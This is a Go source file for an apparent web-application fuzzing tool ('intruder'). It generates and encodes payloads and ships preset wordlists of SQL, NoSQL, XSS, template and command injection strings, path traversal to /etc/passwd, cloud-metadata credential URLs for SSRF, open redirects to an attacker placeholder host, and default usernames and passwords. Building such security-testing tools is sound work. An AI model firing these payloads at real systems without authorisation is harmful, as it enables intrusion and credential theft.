package intruder

import (
	"bufio"
	"crypto/hmac"
	"crypto/md5"  //nolint:gosec // offered as a payload transform, not for security
	"crypto/sha1" //nolint:gosec // offered as a payload transform, not for security
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"
)

// ProcessorStep represents an ordered, parameterized payload transformation or skip rule.
type ProcessorStep struct {
	Op   string `json:"op"`
	Arg1 string `json:"arg1,omitempty"`
	Arg2 string `json:"arg2,omitempty"`
}

// CustomIteratorSpec joins items across up to 4 position lists using Separator.
type CustomIteratorSpec struct {
	Separator string     `json:"separator"`
	Sets      [][]string `json:"sets"`
}

// UsernameGenSpec generates common enterprise username permutations from first + last name.
type UsernameGenSpec struct {
	First string `json:"first"`
	Last  string `json:"last"`
}

// BruteForceSpec generates lexicographic character permutations of lengths MinLen..MaxLen.
type BruteForceSpec struct {
	Charset string `json:"charset"`
	MinLen  int    `json:"minLen"`
	MaxLen  int    `json:"maxLen"`
}

// DateRangeSpec generates formatted date strings from From to To stepping StepDays.
type DateRangeSpec struct {
	From     string `json:"from"`
	To       string `json:"to"`
	Format   string `json:"format,omitempty"` // YYYY-MM-DD (default), DD/MM/YYYY, MM/DD/YYYY
	StepDays int    `json:"stepDays,omitempty"`
}

// CharBlocksSpec generates repeated-character length blocks (e.g. A, AA, AAA...) for buffer/length fuzzing.
type CharBlocksSpec struct {
	Char  string `json:"char"`
	Start int    `json:"start"`
	End   int    `json:"end"`
	Step  int    `json:"step"`
}

// PayloadSpec describes how to produce one payload set, either from an explicit
// list or by generating a numeric range.
type PayloadSpec struct {
	// List is an explicit set of payloads (one per line in the UI).
	List []string `json:"list"`
	// Numbers, when set, generates a numeric sequence.
	Numbers *NumberRange `json:"numbers,omitempty"`
	// Iterator generates combinations joined by a separator.
	Iterator *CustomIteratorSpec `json:"iterator,omitempty"`
	// FrobberSource replaces one character at a time in the source string across printable shifts.
	FrobberSource string `json:"frobberSource,omitempty"`
	// UsernameGen builds permutations from first + last names.
	UsernameGen *UsernameGenSpec `json:"usernameGen,omitempty"`
	// BruteForce generates charset permutations across MinLen..MaxLen.
	BruteForce *BruteForceSpec `json:"bruteForce,omitempty"`
	// Dates generates sequential formatted dates.
	Dates *DateRangeSpec `json:"dates,omitempty"`
	// NullCount repeats empty payloads NullCount times for timing/baseline scans.
	NullCount int `json:"nullCount,omitempty"`
	// CharBlocks generates increasing blocks of Char from Start..End stepping Step.
	CharBlocks *CharBlocksSpec `json:"charBlocks,omitempty"`
	// Processors are applied in order to every generated payload.
	Processors []Processor `json:"processors,omitempty"`
	// ProcessorSteps are ordered parameterized transformations or skip rules.
	ProcessorSteps []ProcessorStep `json:"processorSteps,omitempty"`
}

// NumberRange generates From, From+Step, … up to and including To (when the
// step lands on it). Step defaults to 1; a From greater than To with a
// positive step yields nothing.
type NumberRange struct {
	From int `json:"from"`
	To   int `json:"to"`
	Step int `json:"step"`
	// Pad, when > 0, zero-pads each number to that width ("007").
	Pad int `json:"pad"`
}

// Processor names a transform applied to each payload value. Unknown or empty
// processors are treated as identity.
type Processor string

const (
	ProcNone         Processor = ""
	ProcURLEncode    Processor = "url"
	ProcURLDecode    Processor = "urldecode"
	ProcBase64       Processor = "base64"
	ProcBase64Decode Processor = "base64decode"
	ProcHex          Processor = "hex"
	ProcHexDecode    Processor = "hexdecode"
	ProcLower        Processor = "lower"
	ProcUpper        Processor = "upper"
	ProcReverse      Processor = "reverse"
	ProcMD5          Processor = "md5"
	ProcSHA1         Processor = "sha1"
	ProcSHA256       Processor = "sha256"
)

// Generate expands a spec into concrete payloads, with processors and ordered rules applied.
func (s PayloadSpec) Generate() []string {
	var base []string
	switch {
	case s.Numbers != nil:
		base = s.Numbers.expand()
	case s.Iterator != nil:
		base = expandCustomIterator(*s.Iterator)
	case s.FrobberSource != "":
		base = expandFrobber(s.FrobberSource)
	case s.UsernameGen != nil:
		base = expandUsernames(*s.UsernameGen)
	case s.BruteForce != nil:
		base = expandBruteForce(*s.BruteForce)
	case s.Dates != nil:
		base = expandDateRange(*s.Dates)
	case s.NullCount > 0:
		base = expandNullPayloads(s.NullCount)
	case s.CharBlocks != nil:
		base = expandCharBlocks(*s.CharBlocks)
	default:
		base = append(base, s.List...)
	}
	if len(s.Processors) == 0 && len(s.ProcessorSteps) == 0 {
		return base
	}
	compiledSteps := compileProcessorSteps(s.ProcessorSteps)
	out := make([]string, 0, len(base))
	for _, v := range base {
		cur := ApplyProcessors(v, s.Processors)
		var skip bool
		cur, skip = applyCompiledSteps(cur, compiledSteps)
		if !skip {
			out = append(out, cur)
		}
	}
	return out
}

func expandBruteForce(spec BruteForceSpec) []string {
	charset := spec.Charset
	if charset == "" {
		charset = "abcdefghijklmnopqrstuvwxyz0123456789"
	}
	minL := max(1, spec.MinLen)
	maxL := min(5, max(minL, spec.MaxLen))
	runes := []rune(charset)
	if len(runes) == 0 {
		return nil
	}
	const maxBrute = 100_000
	var out []string
	var walk func(prefix []rune, target int)
	walk = func(prefix []rune, target int) {
		if len(out) >= maxBrute {
			return
		}
		if len(prefix) == target {
			out = append(out, string(prefix))
			return
		}
		for _, ch := range runes {
			if len(out) >= maxBrute {
				return
			}
			walk(append(prefix, ch), target)
		}
	}
	for l := minL; l <= maxL && len(out) < maxBrute; l++ {
		walk(make([]rune, 0, l), l)
	}
	return out
}

func expandDateRange(spec DateRangeSpec) []string {
	start, err := time.Parse("2006-01-02", strings.TrimSpace(spec.From))
	if err != nil {
		start = time.Now().UTC()
	}
	end, err := time.Parse("2006-01-02", strings.TrimSpace(spec.To))
	if err != nil {
		end = start.AddDate(0, 0, 30)
	}
	if end.Before(start) {
		return nil
	}
	step := max(1, spec.StepDays)
	const maxDates = 50_000
	var out []string
	for cur := start; !cur.After(end) && len(out) < maxDates; cur = cur.AddDate(0, 0, step) {
		switch spec.Format {
		case "DD/MM/YYYY":
			out = append(out, cur.Format("02/01/2006"))
		case "MM/DD/YYYY":
			out = append(out, cur.Format("01/02/2006"))
		default:
			out = append(out, cur.Format("2006-01-02"))
		}
	}
	return out
}

func expandNullPayloads(n int) []string {
	if n <= 0 {
		return nil
	}
	if n > 50_000 {
		n = 50_000
	}
	return make([]string, n)
}

func expandCharBlocks(spec CharBlocksSpec) []string {
	ch := spec.Char
	if ch == "" {
		ch = "A"
	}
	step := max(1, spec.Step)
	start := max(0, spec.Start)
	end := min(65536, max(start, spec.End))
	const maxItems = 50_000
	var out []string
	for n := start; n <= end && len(out) < maxItems; n += step {
		out = append(out, strings.Repeat(ch, n))
	}
	return out
}

func expandCustomIterator(spec CustomIteratorSpec) []string {
	nonEmpty := make([][]string, 0, len(spec.Sets))
	for _, set := range spec.Sets {
		if len(set) > 0 {
			nonEmpty = append(nonEmpty, set)
		}
	}
	if len(nonEmpty) == 0 {
		return nil
	}
	combos, _ := cartesianCapped(nonEmpty, 50000)
	out := make([]string, 0, len(combos))
	for _, parts := range combos {
		out = append(out, strings.Join(parts, spec.Separator))
	}
	return out
}

func expandFrobber(src string) []string {
	b := []byte(src)
	if len(b) == 0 {
		return nil
	}
	out := make([]string, 0, len(b))
	for i := range b {
		dup := append([]byte(nil), b...)
		if dup[i] == 'z' || dup[i] == 'Z' || dup[i] == '9' {
			dup[i]--
		} else {
			dup[i]++
		}
		out = append(out, string(dup))
	}
	return out
}

func expandUsernames(u UsernameGenSpec) []string {
	first := strings.ToLower(strings.TrimSpace(u.First))
	last := strings.ToLower(strings.TrimSpace(u.Last))
	if first == "" && last == "" {
		return nil
	}
	if first == "" {
		return []string{last}
	}
	if last == "" {
		return []string{first}
	}
	fi := first[:1]
	li := last[:1]
	candidates := []string{
		first + "." + last,
		first + last,
		fi + last,
		first + "_" + last,
		first + "-" + last,
		last + "." + first,
		first + li,
		first,
		last,
	}
	seen := make(map[string]bool, len(candidates))
	out := make([]string, 0, len(candidates))
	for _, c := range candidates {
		if !seen[c] {
			seen[c] = true
			out = append(out, c)
		}
	}
	return out
}

type compiledStep struct {
	step ProcessorStep
	re   *regexp.Regexp
}

func compileProcessorSteps(steps []ProcessorStep) []compiledStep {
	out := make([]compiledStep, len(steps))
	for i, st := range steps {
		out[i].step = st
		if (st.Op == "regex_replace" || st.Op == "skip_regex") && st.Arg1 != "" {
			out[i].re, _ = regexp.Compile(st.Arg1)
		}
	}
	return out
}

// ApplyProcessorSteps applies ordered parameterized transforms and returns skip=true
// if a skip_regex rule matches.
func ApplyProcessorSteps(value string, steps []ProcessorStep) (string, bool) {
	return applyCompiledSteps(value, compileProcessorSteps(steps))
}

func applyCompiledSteps(value string, steps []compiledStep) (string, bool) {
	for _, cs := range steps {
		st := cs.step
		switch st.Op {
		case "prefix":
			value = st.Arg1 + value
		case "suffix":
			value = value + st.Arg1
		case "replace":
			value = strings.ReplaceAll(value, st.Arg1, st.Arg2)
		case "regex_replace":
			if cs.re != nil {
				value = cs.re.ReplaceAllString(value, st.Arg2)
			}
		case "hmac_sha256":
			mac := hmac.New(sha256.New, []byte(st.Arg1))
			mac.Write([]byte(value))
			value = hex.EncodeToString(mac.Sum(nil))
		case "skip_regex":
			if cs.re != nil && cs.re.MatchString(value) {
				return "", true
			}
		case "url_key":
			var b strings.Builder
			for _, c := range []byte(value) {
				if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') {
					b.WriteByte(c)
				} else {
					fmt.Fprintf(&b, "%%%02X", c)
				}
			}
			value = b.String()
		case "url_all":
			var b strings.Builder
			for _, c := range []byte(value) {
				fmt.Fprintf(&b, "%%%02X", c)
			}
			value = b.String()
		default:
			value = applyOne(value, Processor(st.Op))
		}
	}
	return value, false
}

func (r NumberRange) expand() []string {
	step := r.Step
	if step == 0 {
		step = 1
	}
	var out []string
	// Bound the count so a pathological range can't allocate without limit.
	const maxCount = 1_000_000
	n := 0
	if step > 0 {
		for v := r.From; v <= r.To && n < maxCount; v += step {
			out = append(out, r.format(v))
			n++
		}
	} else {
		for v := r.From; v >= r.To && n < maxCount; v += step {
			out = append(out, r.format(v))
			n++
		}
	}
	return out
}

func (r NumberRange) format(v int) string {
	if r.Pad > 0 {
		return fmt.Sprintf("%0*d", r.Pad, v)
	}
	return fmt.Sprintf("%d", v)
}

// ApplyProcessors runs each processor over value in order.
func ApplyProcessors(value string, procs []Processor) string {
	for _, p := range procs {
		value = applyOne(value, p)
	}
	return value
}

func applyOne(value string, p Processor) string {
	switch p {
	case ProcURLEncode:
		return url.QueryEscape(value)
	case ProcURLDecode:
		if unescaped, err := url.QueryUnescape(value); err == nil {
			return unescaped
		}
		return value
	case ProcBase64:
		return base64.StdEncoding.EncodeToString([]byte(value))
	case ProcBase64Decode:
		if dec, err := base64.StdEncoding.DecodeString(value); err == nil {
			return string(dec)
		}
		return value
	case ProcHex:
		return hex.EncodeToString([]byte(value))
	case ProcHexDecode:
		if dec, err := hex.DecodeString(strings.TrimPrefix(value, "0x")); err == nil {
			return string(dec)
		}
		return value
	case ProcLower:
		return strings.ToLower(value)
	case ProcUpper:
		return strings.ToUpper(value)
	case ProcReverse:
		runes := []rune(value)
		for i, j := 0, len(runes)-1; i < j; i, j = i+1, j-1 {
			runes[i], runes[j] = runes[j], runes[i]
		}
		return string(runes)
	case ProcMD5:
		sum := md5.Sum([]byte(value)) //nolint:gosec
		return hex.EncodeToString(sum[:])
	case ProcSHA1:
		sum := sha1.Sum([]byte(value)) //nolint:gosec
		return hex.EncodeToString(sum[:])
	case ProcSHA256:
		sum := sha256.Sum256([]byte(value))
		return hex.EncodeToString(sum[:])
	case "double_url":
		return url.QueryEscape(url.QueryEscape(value))
	case "base64url":
		return base64.RawURLEncoding.EncodeToString([]byte(value))
	case "html_dec":
		var b strings.Builder
		for _, r := range value {
			fmt.Fprintf(&b, "&#%d;", r)
		}
		return b.String()
	case "html_hex":
		var b strings.Builder
		for _, r := range value {
			fmt.Fprintf(&b, "&#x%x;", r)
		}
		return b.String()
	case "unicode_u":
		var b strings.Builder
		for _, r := range value {
			fmt.Fprintf(&b, "\\u%04x", r)
		}
		return b.String()
	case "unicode_pct_u":
		var b strings.Builder
		for _, r := range value {
			fmt.Fprintf(&b, "%%u%04x", r)
		}
		return b.String()
	default:
		return value
	}
}

// Preset wordlists for security assessment and fuzzing.
var presetWordlists = map[string][]string{
	"sqli_auth_bypass": {
		`' OR '1'='1`,
		`' OR 1=1--`,
		`' OR 1=1#`,
		`" OR "1"="1`,
		`admin'--`,
		`' OR ''='`,
		`') OR ('1'='1--`,
		`' UNION SELECT NULL--`,
		`admin' #`,
		`' OR 1=1/*`,
	},
	"xss_basic": {
		`<script>alert(1)</script>`,
		`"><script>alert(1)</script>`,
		`<img src=x onerror=alert(1)>`,
		`"><img src=x onerror=alert(1)>`,
		`<svg onload=alert(1)>`,
		`javascript:alert(1)`,
		`'"><svg/onload=alert(1)>`,
		`<body onload=alert(1)>`,
		`<iframe src="javascript:alert(1)">`,
	},
	"path_traversal": {
		`../../../../etc/passwd`,
		`..%2f..%2f..%2f..%2fetc%2fpasswd`,
		`....//....//....//....//etc/passwd`,
		`/etc/passwd`,
		`C:\Windows\win.ini`,
		`..\..\..\..\Windows\win.ini`,
		`%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
		`/proc/self/environ`,
	},
	"ssrf_internal": {
		`http://127.0.0.1`,
		`http://localhost`,
		`http://169.254.169.254/latest/meta-data/`,
		`http://[::1]`,
		`http://0.0.0.0`,
		`http://127.0.0.1:8080`,
		`http://127.0.0.1:22`,
		`http://metadata.google.internal/computeMetadata/v1/`,
	},
	"common_usernames": {
		`admin`,
		`administrator`,
		`root`,
		`user`,
		`guest`,
		`test`,
		`operator`,
		`support`,
		`demo`,
		`api`,
		`dev`,
		`service`,
		`backup`,
	},
	"common_passwords": {
		`123456`,
		`password`,
		`12345678`,
		`admin`,
		`123456789`,
		`12345`,
		`1234`,
		`password123`,
		`root`,
		`test`,
		`guest`,
		`letmein`,
		`welcome`,
		`master`,
	},
	"cmd_injection": {
		`; id`,
		`| id`,
		`$(id)`,
		"`id`",
		`; whoami`,
		`& whoami`,
		`| whoami`,
		`; cat /etc/passwd`,
	},
	"json_fuzz": {
		`null`,
		`true`,
		`false`,
		`{}`,
		`[]`,
		`-1`,
		`0`,
		`999999999999999999999`,
		`""`,
		`{"$gt":""}`,
	},
	"sqli_polyglots": {
		`'`,
		`"`,
		`' OR '1'='1'-- `,
		`" OR "1"="1"-- `,
		`') OR ('1'='1`,
		`' UNION SELECT NULL--`,
		`' UNION SELECT NULL,NULL--`,
		`' UNION SELECT NULL,NULL,NULL--`,
		`' AND 1=1--`,
		`' AND 1=2--`,
		`' OR SLEEP(5)--`,
		`'; SELECT pg_sleep(5)--`,
		`'; WAITFOR DELAY '0:0:5'--`,
		`1' ORDER BY 1--`,
		`1' ORDER BY 100--`,
		`SLEEP(5)/*' or SLEEP(5) or '" or SLEEP(5) or "*/`,
	},
	"xss_polyglots": {
		`<script>alert(1)</script>`,
		`"><script>alert(1)</script>`,
		`'><script>alert(1)</script>`,
		`<img src=x onerror=alert(1)>`,
		`"><svg/onload=alert(1)>`,
		`<details open ontoggle=alert(1)>`,
		`<body onpageshow=alert(1)>`,
		`javascript:alert(1)`,
		`" autofocus onfocus=alert(1) x="`,
		`' autofocus onfocus=alert(1) x='`,
		`jaVasCript:/*-/*\x60/*\x60/*'/*"/**/(/* */oNcliCk=alert(1) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert(1)//>\x3e`,
		`{{constructor.constructor('alert(1)')()}}`,
	},
	"ssti_polyglots": {
		`{{7*7}}`,
		`${7*7}`,
		`<%= 7*7 %>`,
		`#{7*7}`,
		`*{7*7}`,
		`@(7*7)`,
		`{{991*991}}`,
		`${{991*991}}`,
		`{{7*'7'}}`,
		`{{config}}`,
		`{{self.__init__.__globals__}}`,
		`${T(java.lang.Runtime).getRuntime()}`,
		`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`,
	},
	"lfi_wrapper_traversal": {
		`../../../../etc/passwd`,
		`../../../../../../../etc/passwd`,
		`..%2f..%2f..%2f..%2fetc%2fpasswd`,
		`%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd`,
		`....//....//....//....//etc/passwd`,
		`..;/..;/..;/..;/etc/passwd`,
		`/etc/passwd`,
		`/etc/hosts`,
		`/proc/self/environ`,
		`/proc/self/cmdline`,
		`php://filter/convert.base64-encode/resource=index.php`,
		`php://filter/convert.base64-encode/resource=config.php`,
		`C:\Windows\win.ini`,
		`..\..\..\..\Windows\System32\drivers\etc\hosts`,
	},
	"ssrf_cloud_metadata": {
		`http://127.0.0.1/`,
		`http://127.0.0.1:80/`,
		`http://127.0.0.1:8080/`,
		`http://localhost/`,
		`http://0.0.0.0/`,
		`http://[::1]/`,
		`http://2130706433/`,
		`http://0x7f000001/`,
		`http://127.1/`,
		`http://169.254.169.254/latest/meta-data/`,
		`http://169.254.169.254/latest/meta-data/iam/security-credentials/`,
		`http://169.254.169.254/latest/user-data`,
		`http://metadata.google.internal/computeMetadata/v1/`,
		`http://169.254.169.254/metadata/instance?api-version=2021-02-01`,
		`http://100.100.100.200/latest/meta-data/`,
		`http://169.254.169.254/openstack/latest/meta_data.json`,
	},
	"open_redirect_bypasses": {
		`https://{{ATTACKER_HOST}}/`,
		`//{{ATTACKER_HOST}}/`,
		`///{{ATTACKER_HOST}}/`,
		`////{{ATTACKER_HOST}}/`,
		`https:{{ATTACKER_HOST}}/`,
		`http://{{ATTACKER_HOST}}`,
		`/%2f{{ATTACKER_HOST}}`,
		`/%5c{{ATTACKER_HOST}}`,
		`/\{{ATTACKER_HOST}}`,
		`https://{{TARGET_HOST}}@{{ATTACKER_HOST}}`,
		`https://{{ATTACKER_HOST}}#{{TARGET_HOST}}`,
		`https://{{ATTACKER_HOST}}?{{TARGET_HOST}}`,
	},
	"crlf_header_injection": {
		`%0d%0aX-VEXAR-Inject: crlf`,
		`%0aX-VEXAR-Inject: crlf`,
		`%0dX-VEXAR-Inject: crlf`,
		`%E5%98%8A%E5%98%8DX-VEXAR-Inject: crlf`,
		`\r\nX-VEXAR-Inject: crlf`,
		`%0d%0aSet-Cookie: vexar=1`,
	},
	"nosqli_payloads": {
		`{"$ne":null}`,
		`{"$ne":""}`,
		`{"$gt":""}`,
		`{"$regex":".*"}`,
		`{"$where":"1==1"}`,
		`[$ne]=1`,
		`[$gt]=`,
		`[$regex]=.*`,
		`true, $where: '1 == 1'`,
		`'; return '' == '`,
	},
	"api_fuzz_params": {
		`id`, `user_id`, `account_id`, `org_id`, `tenant_id`, `project_id`,
		`role`, `roles`, `admin`, `is_admin`, `isAdmin`, `permissions`, `scope`,
		`debug`, `test`, `internal`, `verbose`, `trace`, `format`,
		`redirect`, `redirect_uri`, `next`, `returnUrl`, `callback`, `url`, `dest`,
		`file`, `filename`, `path`, `template`, `view`, `page`,
		`q`, `query`, `search`, `filter`, `sort`, `order`, `limit`, `offset`, `fields`, `include`, `expand`,
	},
}

// GetPresetWordlists returns a copy of all available built-in wordlists.
func GetPresetWordlists() map[string][]string {
	out := make(map[string][]string, len(presetWordlists))
	for k, v := range presetWordlists {
		out[k] = append([]string(nil), v...)
	}
	return out
}

// GetPresetWordlist returns the slice of string payloads for a given preset key.
func GetPresetWordlist(key string) []string {
	if list, ok := presetWordlists[key]; ok {
		return append([]string(nil), list...)
	}
	return nil
}

// MaxPayloadFileLineLimit caps how many payload lines are read into memory.
const MaxPayloadFileLineLimit = 100_000

// LoadPayloadLines reads newline-delimited payloads from a reader.
func LoadPayloadLines(r io.Reader, maxLines int) ([]string, error) {
	if maxLines <= 0 {
		maxLines = MaxPayloadFileLineLimit
	}
	scanner := bufio.NewScanner(r)
	buf := make([]byte, 64*1024)
	scanner.Buffer(buf, 1024*1024)

	var lines []string
	for scanner.Scan() {
		line := strings.TrimRight(scanner.Text(), "\r\n")
		lines = append(lines, line)
		if len(lines) >= maxLines {
			break
		}
	}
	if err := scanner.Err(); err != nil {
		return lines, err
	}
	return lines, nil
}

// LoadPayloadFile reads newline-delimited payloads from a file path.
func LoadPayloadFile(path string, maxLines int) ([]string, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	return LoadPayloadLines(f, maxLines)
}
